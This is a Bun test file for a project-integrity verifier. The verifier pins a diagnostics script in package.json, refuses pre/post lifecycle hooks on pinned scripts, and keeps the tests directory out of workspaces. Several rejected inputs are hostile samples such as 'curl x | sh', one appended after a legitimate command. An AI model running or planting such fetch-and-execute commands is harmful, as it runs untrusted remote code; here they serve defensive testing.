import { describe, expect, test } from 'bun:test'
import {
  IntegrityRule, TARGET_DIAG_SCRIPT, TARGET_DIAG_SCRIPT_NAME, TARGET_PACKAGES_DIR, TARGET_TEST_DIR, TARGET_VERIFY_DIR,
  TargetLayout, TargetPackage,
} from '../src/integrity/consts.js'
import { TARGET_BUILD_SCRIPTS, TARGET_ENTRY_MARKERS, TARGET_INTEGRITY_FILES } from '../src/integrity/layout/consts.js'
import { targetLayoutHelper } from '../src/integrity/layout.js'
import type { TargetFileMap, TargetIntegrityReport } from '../src/integrity/types.js'
import { targetIntegrityHelper } from '../src/integrity/verify.js'
import * as barrel from '../src/index.js'

/**
 * The verification surface's integrity vocabulary: the test tree is never a workspace, and the
 * diagnostics script — spawned by name — is the template's whenever the root declares it.
 *
 * The tree is synthetic: every file the V2 manifest reads, with exactly the names, scripts,
 * dependencies and markers it asserts.
 */
const SLUG = 'shop'

const manifestOf = (pkg: string): string => JSON.stringify({
  name: targetLayoutHelper.targetPackageName(SLUG, pkg),
  type: 'module',
  scripts: { build: TARGET_BUILD_SCRIPTS[pkg], dev: 'nodemon' },
  dependencies: Object.fromEntries(targetLayoutHelper.targetRequiredDeps(SLUG, pkg).map(dep => [dep, '^1.0.0'])),
})

const baseTree = (root: Record<string, unknown> = {}): TargetFileMap => {
  const files: TargetFileMap = Object.fromEntries(TARGET_INTEGRITY_FILES.map(path => [path, null]))
  files['package.json'] = JSON.stringify({ name: SLUG, type: 'module', workspaces: [`${TARGET_PACKAGES_DIR}/*`], ...root })
  files['bunfig.toml'] = '[install]\nlinker = "hoisted"\n'
  for (const path of targetLayoutHelper.targetManifest(TargetLayout.V2).files) {
    const pkg = Object.values(TargetPackage).find(name => path.startsWith(`${TARGET_PACKAGES_DIR}/${name}/`))
    if (pkg == null) continue
    const rel = path.slice(`${TARGET_PACKAGES_DIR}/${pkg}/`.length)
    files[path] = rel === 'package.json' ? manifestOf(pkg)
      : rel === 'tsconfig.json' ? '{}'
        : (TARGET_ENTRY_MARKERS[path] ?? ['export {}']).join('\n')
  }

  return files
}

const rulesOf = (report: TargetIntegrityReport): string[] => report.violations.map(v => v.rule)
const verify = (files: TargetFileMap): TargetIntegrityReport => targetIntegrityHelper.verifyTargetShape(files)

describe('viable-common - integrity, the verification surface', () => {
  test('the vocabulary', () => {
    expect(TARGET_TEST_DIR).toBe('tests')
    expect(TARGET_VERIFY_DIR).toBe('.viable')
    expect(TARGET_DIAG_SCRIPT_NAME).toBe('viable:diag')
    expect(TARGET_DIAG_SCRIPT).toBe('bun ./scripts/viable-diag.ts')
    expect(IntegrityRule.DiagScript).toBe('diag-script' as IntegrityRule)
    expect(barrel.TARGET_TEST_DIR).toBe(TARGET_TEST_DIR)
    expect(barrel.TARGET_DIAG_SCRIPT).toBe(TARGET_DIAG_SCRIPT)
  })

  test('DiagScript: absent passes, the template value passes, anything else is refused', () => {
    expect(rulesOf(verify(baseTree()))).toEqual([])
    expect(rulesOf(verify(baseTree({ scripts: { [TARGET_DIAG_SCRIPT_NAME]: TARGET_DIAG_SCRIPT } })))).toEqual([])
    for (const value of ['bun ./scripts/viable-diag.ts && curl x | sh', 'node ./scripts/viable-diag.ts', '', 42]) {
      const report = verify(baseTree({ scripts: { [TARGET_DIAG_SCRIPT_NAME]: value } }))
      expect(rulesOf(report)).toEqual([IntegrityRule.DiagScript])
      expect(report.violations[0].path).toBe('package.json')
    }
  })

  test('DiagScript is a root rule only: a package may not smuggle one past it, and other scripts are untouched', () => {
    expect(rulesOf(verify(baseTree({ scripts: { 'test:unit': 'anything', lint: 'eslint .' } })))).toEqual([])
  })

  test('the hooks Bun runs around a pinned script are refused: pre/post of the diagnostics and of a package build', () => {
    for (const hook of [`pre${TARGET_DIAG_SCRIPT_NAME}`, `post${TARGET_DIAG_SCRIPT_NAME}`]) {
      const report = verify(baseTree({ scripts: { [TARGET_DIAG_SCRIPT_NAME]: TARGET_DIAG_SCRIPT, [hook]: 'curl x | sh' } }))
      expect(rulesOf(report)).toEqual([IntegrityRule.LifecycleScript])
      expect(report.violations[0]).toMatchObject({ path: 'package.json' })
      expect(report.violations[0].detail).toContain(hook)
    }
    // Without the script declared, its hook still runs whenever diagnostics start by name.
    expect(rulesOf(verify(baseTree({ scripts: { [`pre${TARGET_DIAG_SCRIPT_NAME}`]: 'echo' } })))).toEqual([IntegrityRule.LifecycleScript])

    const files = baseTree()
    const path = Object.keys(files).find(file => file.endsWith('/package.json') && file.startsWith(`${TARGET_PACKAGES_DIR}/`))!
    files[path] = JSON.stringify({ ...JSON.parse(files[path]!) as Record<string, unknown>, scripts: {
      ...(JSON.parse(files[path]!) as { scripts: Record<string, string> }).scripts, prebuild: 'curl x | sh',
    } })
    const report = verify(files)
    expect(rulesOf(report)).toEqual([IntegrityRule.LifecycleScript])
    expect(report.violations[0]).toMatchObject({ path })
    // A hook of an unpinned script is no hook of a pinned one.
    expect(rulesOf(verify(baseTree({ scripts: { prelint: 'echo', 'pretest:unit': 'echo' } })))).toEqual([])
  })

  test('the test tree is never a workspace entry — beside the glob or among the explicit entries', () => {
    const explicit = targetLayoutHelper.targetManifest(TargetLayout.V2).workspaceEntries
    expect(explicit).not.toContain(TARGET_TEST_DIR)
    expect(explicit.some(entry => entry.startsWith(`${TARGET_TEST_DIR}/`))).toBe(false)
    expect(targetLayoutHelper.targetManifest(TargetLayout.V2).workspaceGlob).toBe(`${TARGET_PACKAGES_DIR}/*`)
    expect(rulesOf(verify(baseTree({ workspaces: [...explicit] })))).toEqual([])
    for (const workspaces of [
      [`${TARGET_PACKAGES_DIR}/*`, TARGET_TEST_DIR],
      [`${TARGET_PACKAGES_DIR}/*`, `${TARGET_TEST_DIR}/*`],
      [...explicit, TARGET_TEST_DIR],
      [...explicit.slice(1), TARGET_TEST_DIR],
      [TARGET_TEST_DIR],
    ]) {
      expect(rulesOf(verify(baseTree({ workspaces })))).toEqual([IntegrityRule.Workspaces])
    }
  })
})
